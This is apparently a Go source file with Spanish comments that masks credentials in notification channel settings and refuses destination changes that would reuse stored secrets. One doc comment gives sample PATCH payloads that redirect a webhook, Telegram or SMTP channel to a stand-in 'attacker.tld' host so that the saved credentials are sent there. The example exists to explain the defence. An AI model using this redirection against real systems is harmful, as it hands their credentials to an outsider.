package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix es el prefijo que marca un valor enmascarado. Cuando la API devuelve credenciales, reemplaza el
// contenido real por un valor con este prefijo; si la API de actualización recibe un valor con este prefijo,
// entiende «conservar el valor original de la base».
//
// Se usa un prefijo y no una cadena vacía ni una constante fija para poder incluir de paso algo de información
// reconocible (ver MaskedValue), de modo que el usuario distinga «qué bot es este» sin volver a pegar el secreto.
const MaskedPrefix = "__masked__"

// MaskedValue genera un valor enmascarado:
//
//	"__masked__"              el valor original es muy corto; no se da ninguna pista
//	"__masked__:…ab12cd"      incluye los últimos 6 caracteres del original como pista para reconocerlo
//
// Mostrar solo los últimos 6 caracteres es deliberado: lo que identifica una dirección de Webhook está al final
// (como la key de WeCom o el id del bot de Feishu), mientras que el prefijo es igual para todos los bots y no
// ayuda a distinguirlos. Los últimos 6 no bastan para reconstruir la credencial, pero sí para que quien
// configura reconozca «es el de mi grupo».
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked informa si un valor está enmascarado (es decir, si no se modificó después de que la API lo devolviera).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig devuelve una copia de la configuración con los campos de credenciales del canal enmascarados.
//
// Si el tipo de canal es desconocido devuelve un map vacío y no la configuración original: es preferible que la UI
// muestre «configuración no disponible» a devolver completo un contenido original que quizá lleve credenciales
// cuando no se reconoce el tipo. Los campos que no son credenciales se conservan tal cual, para que la UI los
// muestre con normalidad.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Las estructuras anidadas como headers se tratan enteras como una sola credencial: decidir subclave por subclave
		// exigiría que cada canal declarara además otra regla de «qué subclaves son credenciales», con una complejidad
		// muy superior al beneficio.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials indica que «cambió la dirección de destino, pero el llamador no se
// pronunció sobre los campos de credenciales». Se devuelve esto en lugar de dejarlo pasar o descartar las
// credenciales en silencio; las razones están en PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // claves de destino que cambiaron
	Missing []string // claves de credenciales no indicadas de forma explícita
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "La dirección de destino (" + strings.Join(e.Changed, ", ") + ") cambió; vuelve a completar también los campos de credenciales (" +
		strings.Join(e.Missing, ", ") + "): escribe el valor nuevo o déjalos vacíos de forma explícita si ya no hacen falta credenciales. " +
		"Las credenciales anteriores solo valen para la dirección antigua; seguir usándolas sería entregarlas a la dirección nueva."
}

// PrepareConfigUpdate combina la configuración del canal y trata el caso, delicado para la seguridad, de que
// «cambie la dirección de destino».
//
// Reemplaza al MergeConfig a secas en la ruta de actualización de canales y resuelve esta vía, comprobada en la
// práctica: la dirección de destino (a dónde va el mensaje) y las credenciales (con qué identidad se envía) son
// dos grupos de campos independientes, y MergeConfig conserva el valor de la base para toda «clave no
// mencionada». Así, a cualquiera que pueda hacer PATCH del canal le bastaba con **cambiar solo la dirección y
// callar sobre las credenciales** para que el servidor enviara las credenciales reales a un endpoint suyo:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → el encabezado Authorization original sale con la solicitud
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<Token real>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → tras STARTTLS entrega usuario y contraseña
//
// Esa vía es totalmente silenciosa y no depende de redirecciones (por eso rechazar los saltos a otro host no la
// frena), y además derriba el objetivo del enmascarado de este paquete: «no devolver credenciales al navegador».
//
// Regla: si alguna clave de destino cambia a un valor nuevo, el llamador debe pronunciarse de forma explícita sobre
// **cada** clave de credencial:
//   - da un valor nuevo → se usa el nuevo
//   - pasa una cadena vacía explícita → ese campo ya no necesita credencial (se conserva la semántica de vaciar)
//   - devuelve el valor enmascarado tal cual, o no menciona la clave → se rechaza
//
// El tercer caso también se rechaza porque «valor enmascarado» significa justamente «seguir con la credencial
// anterior», y esta solo vale para la dirección anterior. A propósito no se «descartan las credenciales
// automáticamente»: en los campos de credenciales opcionales (headers de webhook, password de email) eso se
// convertiría en silencio en «ya no hay autenticación, pero la API devuelve 200», más difícil de diagnosticar
// que un error. Es preferible que el operador lo escriba una vez más.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("El tipo de canal %q no está registrado", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// Si un valor de credencial que no es cadena (p. ej., headers de webhook, que es un objeto) lleva dentro el literal
	// de máscara, el llamador metió el centinela de «conservar el valor original» dentro de la estructura. MergeConfig
	// solo reconoce como máscara «una cadena con el prefijo», así que esta forma se guardaría tal cual como un objeto
	// normal: en la base quedaría de verdad el literal "__masked__" y la autenticación posterior dejaría de
	// funcionar en silencio, sin ningún error. Es preferible rechazarlo.
	//
	// Esta revisión debe ir **al principio de todo**: si la dirección no cambió hay un retorno anticipado, y colocarla
	// después equivaldría a cubrir solo la ruta de «cambiar la dirección» (la primera versión la puso mal
	// justamente así, y las pruebas lo detectaron de inmediato).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Busca las claves de destino que cambiaron de verdad. Un valor enmascarado equivale a «sin cambios».
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// La dirección no cambió: combinación normal (el valor enmascarado conserva el original, la cadena vacía limpia y
		// el resto sobrescribe).
		return MergeConfig(stored, incoming), nil
	}

	// La dirección cambió: se exige indicar de forma explícita cada clave de credencial.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rechaza que se envíe el centinela de máscara dentro de una estructura que no es cadena.
//
// El mecanismo de enmascarado parte de que «el valor completo es una cadena». Los campos de tipo objeto, como headers
// de webhook, solo se pueden enmascarar enteros (escribiendo la cadena "__masked__") o enviar enteros; meter el
// centinela dentro del objeto no expresa «sin cambios» y además se guardaría en la base como valor real.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("El contenido del campo %s incluye la marca de ocultación %q: el campo solo se puede dejar vacío por completo para conservarlo o enviar un valor nuevo completo; no puede llevar la marca dentro de la estructura",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compara si dos valores de configuración son equivalentes. Compara su serialización JSON para
// resolver de paso las diferencias de tipo: el puerto que envía el frontend es number y el que se lee de la base es
// float64, así que un == directo se equivocaría.
//
// «Vacío» debe normalizarse antes de comparar: en este modelo de configuración, la cadena vacía y «la clave no
// existe» son el mismo estado, porque MergeConfig trata la cadena vacía como un vaciado explícito y hace
// delete de la clave. Sin normalizar, un campo de destino opcional que siempre se deja vacío (el único así es
// base_url de Telegram: vacío significa usar la dirección oficial) seguiría este camino:
//
//	al crear se guarda base_url:""  →  el primer guardado borra la clave en MergeConfig
//	→ en el segundo guardado incoming es "" y a stored le falta la clave, así que se interpreta «cambió la dirección»
//	→ la credencial es un valor enmascarado → 400 «La dirección de destino cambió; vuelve a completar también los campos de credenciales»
//
// Desde entonces fallaría cada guardado, salvo que el usuario volviera a pegar el Bot Token, sin haber cambiado nada.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue determina si un valor de configuración está «vacío».
// El criterio debe coincidir con el de vaciado de MergeConfig (strings.TrimSpace(s) == "");
// si no, aparece el hueco en que «MergeConfig cree que hay que borrar y sameConfigValue cree que hay un valor».
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig combina incoming sobre stored, para actualizar la configuración del canal.
//
// Reglas:
//   - clave de incoming con valor enmascarado → conserva el valor original de stored (el usuario no tocó el campo)
//   - clave de incoming con cadena vacía → se considera vaciado explícito y se borra la clave
//   - las demás claves → se sobrescriben con el valor de incoming
//   - claves que están en stored pero no en incoming → se conservan (semántica de actualización parcial)
//
// Hay que dejar claro si la cadena vacía cuenta como «vaciar»: el formulario del frontend envía los campos sin
// llenar como cadena vacía; si se tomara como valor válido, los campos de «dejar vacío para conservar el valor»
// se borrarían de verdad. Aquí se eligió el vaciado explícito porque, cuando el usuario quiere limpiar un campo
// mal configurado, no tiene otra forma de expresarlo (quitar el campo permitiría distinguir «no proporcionado»
// de «proporcionado vacío», pero la UI no usa esa diferencia).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // valor enmascarado = sin modificar, se conserva stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
